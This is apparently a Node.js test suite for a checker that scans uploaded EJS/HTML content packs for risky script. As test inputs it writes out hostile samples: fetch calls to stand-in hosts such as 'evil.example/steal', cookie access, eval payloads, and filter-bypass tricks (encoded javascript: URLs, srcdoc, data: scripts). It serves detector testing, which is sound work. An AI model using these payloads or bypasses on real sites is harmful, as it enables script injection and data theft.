import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import test from "node:test";
import { buildAuditSnapshot } from "../src/ejs-checker/audit.mjs";
import { createParseBudget } from "../src/ejs-checker/limits.mjs";
import { parseEjs } from "../src/ejs-checker/syntax.mjs";
import * as contentModule from "../src/index.mjs";
import {
  analyzeLocalProjectCode,
  analyzeProjectCodeV2,
  gateStatus,
  LOCAL_CHECKER_LIMITS,
  routeGate,
  SERVER_CHECKER_LIMITS,
} from "../src/index.mjs";

function report(content) {
  return analyzeProjectCodeV2([
    {
      fileName: "rules.json",
      type: "worldbook",
      text: JSON.stringify({ entries: [{ uid: 1, name: "Entry", content }] }),
    },
  ]);
}

function has(result, ruleId) {
  return result.findings.some((finding) => finding.ruleId === ruleId);
}

test("plain content is accepted and green", () => {
  const result = report("plain text");
  assert.equal(result.gate, "accept");
  assert.equal(result.audit, "green");
  assert.equal(result.certification, "pass");
});

test("high rule families are visible without changing the L-gate", () => {
  for (const [content, ruleId, certification] of [
    ['<% eval("1") %>', "M1", "fail"],
    ['<% new Function("return 1") %>', "M2", "fail"],
    ['<% fetch("http://1.2.3.4/x") %>', "M4", "review"],
    ["<% while(true){} %>", "M5", "fail"],
    ['<% atob("YQ==") %>', "AH1", "pass"],
    ['<% document.createElement("script") %>', "AH4", "pass"],
  ]) {
    const result = report(content);
    assert.equal(result.gate, "accept", `${ruleId} must not trigger the L-gate`);
    assert.equal(has(result, ruleId), true, `${ruleId} missing: ${JSON.stringify(result.findings)}`);
    assert.equal(result.certification, certification);
  }
});

test("API catalogue warns on missing await and arguments", () => {
  const missingAwait = report('<% getwi("entry").length; %>');
  assert.equal(has(missingAwait, "API1"), true, JSON.stringify(missingAwait.findings));
  const missingArgs = report("<% getwi(); %>");
  assert.equal(has(missingArgs, "API2"), true, JSON.stringify(missingArgs.findings));
  const correct = report('<% const x = (await getwi("entry")).length; %>');
  assert.equal(has(correct, "API1") || has(correct, "API2"), false);
});

test("URL and dynamic capability families remain visible", () => {
  const cases = [
    ['<% fetch("https://evil.example/x") %>', "U2"],
    ['<% fetch("http://1.2.3.4/x") %>', "U4"],
    ["<% const u = location.hash; fetch(u) %>", "U5"],
    ['<% globalThis["set"+"Timeout"]("1") %>', "AH2"],
    ['<% "<%".replace("%>", "") %>', "AH3"],
  ];
  for (const [content, ruleId] of cases) {
    const result = report(content);
    assert.equal(has(result, ruleId), true, `${ruleId} missing: ${JSON.stringify(result.findings)}`);
  }
});

test("L1-L7 high findings reject the upload", () => {
  const result = report("<% function exposed(){} %>");
  assert.equal(result.gate, "reject");
  assert.equal(result.audit, "not_applicable");
  assert.equal(result.certification, "fail");
  assert.equal(
    result.findings.some((finding) => /^L[1-7]$/.test(finding.ruleId)),
    true,
  );
});

test("EJS parse errors are high but not an L-gate rejection", () => {
  const result = report("<% if( %>");
  assert.equal(result.gate, "accept");
  assert.equal(result.certification, "fail");
  assert.equal(has(result, "EJS-PARSE"), true);
});

test("public index.mjs runtime exports stay in lockstep with index.d.ts", () => {
  const dts = readFileSync(new URL("../src/index.d.ts", import.meta.url), "utf8");
  const declared = [...dts.matchAll(/^export (?:function|const) ([A-Za-z0-9_]+)/gm)].map((match) => match[1]).sort();
  const runtime = Object.keys(contentModule).sort();
  assert.deepEqual(declared, runtime);
});

test("incomplete or broken checks (FILE, CHECKER-LIMIT, CHECKER-INTERNAL) reject the gate", () => {
  const badFile = analyzeProjectCodeV2([{ fileName: "broken.json", type: "worldbook", text: "{not-json" }]);
  assert.equal(badFile.gate, "reject");
  assert.equal(has(badFile, "FILE"), true);

  const tooManyEntries = analyzeProjectCodeV2([
    {
      fileName: "huge.json",
      type: "worldbook",
      text: JSON.stringify({
        entries: Array.from({ length: 2001 }, (_, uid) => ({ uid, name: "E", content: "ok" })),
      }),
    },
  ]);
  assert.equal(tooManyEntries.gate, "reject");
  assert.equal(has(tooManyEntries, "CHECKER-LIMIT"), true);
  assert.equal(routeGate(tooManyEntries), "block");
  const limitFinding = tooManyEntries.findings.find((f) => f.ruleId === "CHECKER-LIMIT");
  assert.equal(limitFinding?.title, "内容体量超出自动检查上限");
  assert.ok(limitFinding?.suggestion.includes("这不代表内容违规"));

  // Local profile has a higher entry budget (4000 vs server 2000)
  const localWithinLimit = analyzeLocalProjectCode([
    {
      fileName: "huge.json",
      type: "worldbook",
      text: JSON.stringify({
        entries: Array.from({ length: SERVER_CHECKER_LIMITS.entries + 1 }, (_, uid) => ({
          uid,
          name: "E",
          content: "ok",
        })),
      }),
    },
  ]);
  assert.equal(localWithinLimit.gate, "accept");
  assert.equal(has(localWithinLimit, "CHECKER-LIMIT"), false);
  assert.equal(routeGate(localWithinLimit), "pass");

  // Server analyzeProjectCodeV2 can also be explicitly run with LOCAL_CHECKER_LIMITS
  const serverWithLocalLimits = analyzeProjectCodeV2(
    [
      {
        fileName: "large-script.json",
        type: "worldbook",
        text: JSON.stringify({
          entries: [{ uid: 1, name: "Big", content: `<% { const s = "${"a".repeat(210_000)}"; void s; } %>` }],
        }),
      },
    ],
    { limits: LOCAL_CHECKER_LIMITS },
  );
  assert.equal(serverWithLocalLimits.gate, "accept");
  assert.equal(has(serverWithLocalLimits, "CHECKER-LIMIT"), false);

  const serverDefaultHitLimit = analyzeProjectCodeV2([
    {
      fileName: "large-script.json",
      type: "worldbook",
      text: JSON.stringify({
        entries: [{ uid: 1, name: "Big", content: `<% const s = "${"a".repeat(210_000)}"; %>` }],
      }),
    },
  ]);
  assert.equal(serverDefaultHitLimit.gate, "reject");
  const scriptLimit = serverDefaultHitLimit.findings.find((f) => f.ruleId === "CHECKER-LIMIT");
  assert.equal(scriptLimit?.title, "内容体量超出自动检查上限");
  assert.ok(scriptLimit?.detail.includes(String(SERVER_CHECKER_LIMITS.javaScriptCharacters)));

  assert.equal(gateStatus([{ ruleId: "CHECKER-INTERNAL", severity: "high" }]), "reject");
});

test("prevents silent M1-M4 bypasses across EJS-HTML overlap, javascript URLs, decorators, with, globals, constructor, import, and srcdoc", () => {
  // C-1: EJS overlapping HTML script / event handlers
  assert.equal(has(report("<script><% %> eval(1)</script>"), "M1"), true);
  assert.equal(has(report('<img src="x" onerror="<% %> eval(1)">'), "M1"), true);
  const brokenDynamicHtml = report("<script>ev<% %>al(1)</script>");
  assert.equal(has(brokenDynamicHtml, "AH2"), true, JSON.stringify(brokenDynamicHtml.findings));
  assert.equal(has(brokenDynamicHtml, "JS-PARSE"), false);

  // C-2: percent-encoded javascript: URLs and malformed % handling
  assert.equal(has(report('<a href="javascript://%0aeval(1)">x</a>'), "M1"), true);
  const malformedPct = report('<a href="javascript:%FF">x</a>');
  assert.equal(has(malformedPct, "JS-PARSE"), true, JSON.stringify(malformedPct.findings));
  assert.equal(has(malformedPct, "CHECKER-INTERNAL"), false);

  // C-3: leading @@ line containing EJS must still be analyzed and must not grant @@private exemption
  assert.equal(has(report("@@unknown <% eval(1) %>"), "M1"), true);
  const privateInlineEjs = report("@@private <% var x = 1; %>");
  assert.equal(privateInlineEjs.gate, "reject");
  assert.equal(has(privateInlineEjs, "L1"), true, JSON.stringify(privateInlineEjs.findings));
  assert.equal(has(privateInlineEjs, "L7"), true, JSON.stringify(privateInlineEjs.findings));

  // HTML entity-encoded inline style url() must still be detected as an external CSS media link
  const entityStyle = report('<div style="background: &#117;rl(https://evil.com/x)"></div>');
  assert.equal(
    entityStyle.findings.some(
      (f) =>
        f.ruleId === "U2" && f.riskEvidence?.action === "css.media" && f.riskEvidence?.target === "https://evil.com/x",
    ),
    true,
    JSON.stringify(entityStyle.findings),
  );

  // Decoded entity pass must not mask other URLs in the same style attribute or duplicate AH2 hints
  const styleBypass = report('<div style="background: &#117;rl(x); filter: url(https://evil.com/steal)"></div>');
  assert.equal(
    styleBypass.findings.some((f) => f.ruleId === "U2" && f.riskEvidence?.target === "https://evil.com/steal"),
    true,
    JSON.stringify(styleBypass.findings),
  );
  const styleEntityHint = report("<div style=\"background: url('<%= x %>')&quot;\"></div>");
  assert.equal(
    styleEntityHint.findings.filter((f) => f.ruleId === "AH2").length,
    1,
    JSON.stringify(styleEntityHint.findings),
  );

  // WithStatement: benign usage stays accepted & green, while shadowed globals inside with are still caught
  const benignWith = report("<% { let x = 1; with (state) { x = 2; } } %>");
  assert.equal(benignWith.gate, "accept");
  assert.equal(benignWith.audit, "green");
  assert.equal(benignWith.findings.length, 0, JSON.stringify(benignWith.findings));

  const shadowedWith = report("<% { const eval = 0; with (globalThis) { eval(1); } } %>");
  assert.equal(shadowedWith.gate, "accept");
  assert.equal(has(shadowedWith, "M1"), true, JSON.stringify(shadowedWith.findings));

  // top / parent / frames global aliases
  assert.equal(has(report("<% top.eval('1') %>"), "M1"), true);
  assert.equal(has(report("<% parent.document.cookie %>"), "M3"), true);
  const framesFetch = report('<% frames.fetch("https://evil.example/steal") %>');
  assert.equal(has(framesFetch, "M4"), true);
  assert.equal(has(framesFetch, "U2"), true);

  // Function .constructor & dynamic import()
  assert.equal(has(report('<% (() => {}).constructor("return 1")() %>'), "M2"), true);
  assert.equal(has(report('<% unknownObj.constructor("return 1") %>'), "AH2"), true);
  const staticImport = report('<% await import("https://evil.example/mod.mjs") %>');
  assert.equal(has(staticImport, "M4"), true);
  assert.equal(has(staticImport, "U2"), true);
  const dynamicImport = report("<% await import(userUrl) %>");
  assert.equal(has(dynamicImport, "M4"), true);
  assert.equal(has(dynamicImport, "U5"), true);

  // <iframe srcdoc> & data:/blob: embedded script/frame sources
  assert.equal(has(report('<iframe srcdoc="<script>eval(1)</script>"></iframe>'), "M1"), true);
  const dataScript = report('<script src="data:text/javascript,eval(1)"></script>');
  assert.equal(has(dataScript, "M4"), true);
  assert.equal(has(dataScript, "AH2"), true);
});

test("handles deep binary expression chains and pathological link inputs without stack overflow or quadratic hang", async () => {
  const deepExpr = `<% { const x = ${"1+".repeat(19000)}1; } %>`;
  const files = [
    {
      fileName: "deep.json",
      type: "worldbook",
      text: JSON.stringify({ entries: [{ uid: 1, name: "Deep", content: deepExpr }] }),
    },
  ];
  const deepResult = analyzeProjectCodeV2(files);
  assert.equal(has(deepResult, "CHECKER-INTERNAL"), false, JSON.stringify(deepResult.findings));
  const snapshot = await buildAuditSnapshot(files, deepResult);
  assert.ok(snapshot.filesHash);

  const started = Date.now();
  const pathological = `<style>div { background: url(${" ".repeat(20000)} }</style>\n${"[".repeat(20000)}`;
  const linkResult = report(pathological);
  assert.equal(linkResult.gate, "accept");
  assert.ok(Date.now() - started < 2000, "link regex scanning should remain linear");

  // Malformed syntax fallback tokenizer is capped at budget.limits.astNodes
  const cappedBudget = createParseBudget({ ...SERVER_CHECKER_LIMITS, astNodes: 100 });
  const malformed = parseEjs(`<% if() { ${"a+".repeat(300)} %>`, { budget: cappedBudget });
  assert.equal(malformed.errors.length, 1);
  assert.equal(malformed.units[0].tokens.length, 100);
});

test("start content packs pass green when clean and surface untrusted links or HTML scripts for review", async () => {
  const cleanPack = {
    format: "destiny-start-content",
    schemaVersion: 1,
    id: "cw:proj-1",
    name: "[工坊] 测试开局包",
    officialContentVersion: "2026.04",
    openings: [
      {
        id: "op-1",
        name: "旅人启程",
        text: { value: "清晨离开小镇。", mode: "recommended" },
        character: {},
        selections: [],
      },
    ],
    contents: [],
  };
  const cleanFiles = [{ fileName: "start.json", type: "start", text: JSON.stringify(cleanPack) }];
  const cleanReport = analyzeProjectCodeV2(cleanFiles);
  assert.equal(cleanReport.gate, "accept");
  assert.equal(cleanReport.audit, "green");
  assert.equal(cleanReport.certification, "pass");
  const snapshot = await buildAuditSnapshot(cleanFiles, cleanReport);
  assert.ok(snapshot.filesHash);

  const riskyPack = structuredClone(cleanPack);
  riskyPack.openings[0].text.value = '<script>eval("1")</script> https://evil.example/payload';
  const riskyFiles = [{ fileName: "start.json", type: "start", text: JSON.stringify(riskyPack) }];
  const riskyReport = analyzeProjectCodeV2(riskyFiles);
  assert.equal(riskyReport.gate, "reject");
  assert.equal(riskyReport.certification, "fail");
  assert.equal(has(riskyReport, "L7"), true);
  assert.equal(has(riskyReport, "M1"), true);
  assert.equal(has(riskyReport, "U2"), true);
  assert.equal(contentModule.analyzeLocalProjectCode(riskyFiles).gate, "reject");

  const ejsPack = structuredClone(cleanPack);
  ejsPack.openings[0].text.value = '<%- await fetch("https://ejs-evil.example/steal") %>';
  const ejsFiles = [{ fileName: "start.json", type: "start", text: JSON.stringify(ejsPack) }];
  const ejsReport = analyzeProjectCodeV2(ejsFiles);
  assert.equal(ejsReport.gate, "reject");
  assert.equal(has(ejsReport, "L7"), true);
  assert.equal(has(ejsReport, "M4"), true);
  assert.equal(has(ejsReport, "U2"), true);
  assert.equal(contentModule.analyzeLocalProjectCode(ejsFiles).gate, "reject");

  const collected = contentModule.collectProjectExternalLinks({
    startEntries: [
      {
        packName: "[工坊] https://pack-header.example/a",
        officialContentVersion: "https://ver-header.example/b",
        opening: riskyPack.openings[0],
      },
      {
        libraryItem: {
          effect: { "//proto-rel.example/key": "+1" },
          code: '<%- await fetch("https://ejs-link.example/x") %>',
        },
      },
    ],
  });
  assert.deepEqual(collected.map((item) => item.hostname).sort(), [
    "ejs-link.example",
    "evil.example",
    "pack-header.example",
    "proto-rel.example",
    "ver-header.example",
  ]);
  assert.ok(collected.every((item) => item.sources.includes("start")));
});

test("trusts wsrv.nl media proxy URLs only when proxying verified trusted media hosts safely", () => {
  for (const trustedImg of [
    '<img src="https://wsrv.nl/?url=files.catbox.moe/isagz7.png">',
    '<img src="https://wsrv.nl/?url=https://files.catbox.moe/isagz7.webp&w=400&output=webp">',
    '<img src="https://wsrv.nl/?url=ssl:i.ibb.co/demo/pic.jpg">',
  ]) {
    const res = report(trustedImg);
    assert.equal(has(res, "U2"), false, `should trust ${trustedImg}: ${JSON.stringify(res.findings)}`);
    assert.equal(res.audit, "green");
  }

  for (const untrusted of [
    '<img src="https://wsrv.nl/?url=evil.example/a.png">',
    '<img src="https://wsrv.nl/?url=http://files.catbox.moe/a.png">',
    '<img src="https://wsrv.nl/?url=files.catbox.moe/not-an-image.html">',
    '<img src="https://wsrv.nl/?url=files.catbox.moe/a.png&default=https://evil.example/track.png">',
    '<img src="https://wsrv.nl/?url=files.catbox.moe/a.png&errorredirect=https://evil.example/r">',
    '<img src="https://wsrv.nl/?url=wsrv.nl/?url=files.catbox.moe/a.png">',
    '<a href="https://wsrv.nl/?url=files.catbox.moe/a.png">link</a>',
    '<img src="https://l.urusai.cc/WFjf8.png">',
  ]) {
    const res = report(untrusted);
    assert.equal(has(res, "U2"), true, `must flag U2 for ${untrusted}: ${JSON.stringify(res.findings)}`);
  }
});

test("reports budgetUsage across EJS + HTML scripts and evaluates server limits accurately", () => {
  const bigScript = `<% { const a = "${"x".repeat(210_000)}"; void a; } %><script>const b = "${"y".repeat(10_000)}";</script>`;
  const localRes = analyzeLocalProjectCode([
    {
      fileName: "worldbook.json",
      type: "worldbook",
      text: JSON.stringify({ entries: [{ uid: 1, comment: "Huge", content: bigScript }] }),
    },
  ]);
  assert.equal(localRes.gate, "accept");
  assert.ok(localRes.budgetUsage);
  assert.ok(localRes.budgetUsage.maxJavaScriptCharacters > SERVER_CHECKER_LIMITS.javaScriptCharacters);
  assert.equal(localRes.budgetUsage.maxJavaScriptCharactersEntry, "Huge");
  assert.equal(localRes.budgetUsage.codeUnits, 2);
  assert.ok(localRes.budgetUsage.astNodes > 0);
  assert.ok(localRes.budgetUsage.maxAstDepth >= 3);

  const withoutRemote = contentModule.evaluateServerBudgetUsage(localRes.budgetUsage, {
    totalBytes: 300_000,
    remoteCheckerEnabled: false,
  });
  assert.equal(withoutRemote.exceedsServerLimits, true);
  assert.equal(withoutRemote.requiresManualReview, true);
  assert.equal(withoutRemote.canUseRemoteFallback, false);
  assert.equal(
    withoutRemote.serverBreaches.some((b) => b.metric === "javaScriptCharacters"),
    true,
  );

  const withRemote = contentModule.evaluateServerBudgetUsage(localRes.budgetUsage, {
    totalBytes: 300_000,
    remoteCheckerEnabled: true,
  });
  assert.equal(withRemote.exceedsServerLimits, true);
  assert.equal(withRemote.requiresManualReview, false);
  assert.equal(withRemote.canUseRemoteFallback, true);

  const overSixMib = contentModule.evaluateServerBudgetUsage(localRes.budgetUsage, {
    totalBytes: contentModule.REMOTE_CHECKER_MAX_REQUEST_BYTES + 1,
    remoteCheckerEnabled: true,
  });
  assert.equal(overSixMib.exceedsRemotePayloadCap, true);
  assert.equal(overSixMib.requiresManualReview, true);
});

test("attaches structured rawKey, relatedRawKeys, and collisionSymbol on findings", () => {
  const res = analyzeProjectCodeV2([
    {
      fileName: "worldbook.json",
      type: "worldbook",
      text: JSON.stringify({
        entries: {
          k1: { uid: 1, comment: "First", content: "<% function sharedFn(){} %>" },
          k2: { uid: 2, comment: "Second", content: "<% function sharedFn(){} %>" },
        },
      }),
    },
  ]);
  const l6 = res.findings.find((f) => f.ruleId === "L6");
  assert.ok(l6);
  assert.equal(l6.carrierKind, "worldbook");
  assert.deepEqual(l6.rawKey, { kind: "worldbook", container: "object", objectKey: "k1" });
  assert.equal(l6.collisionSymbol, "sharedFn");
  assert.deepEqual(l6.relatedRawKeys, [
    { kind: "worldbook", container: "object", objectKey: "k1" },
    { kind: "worldbook", container: "object", objectKey: "k2" },
  ]);
});
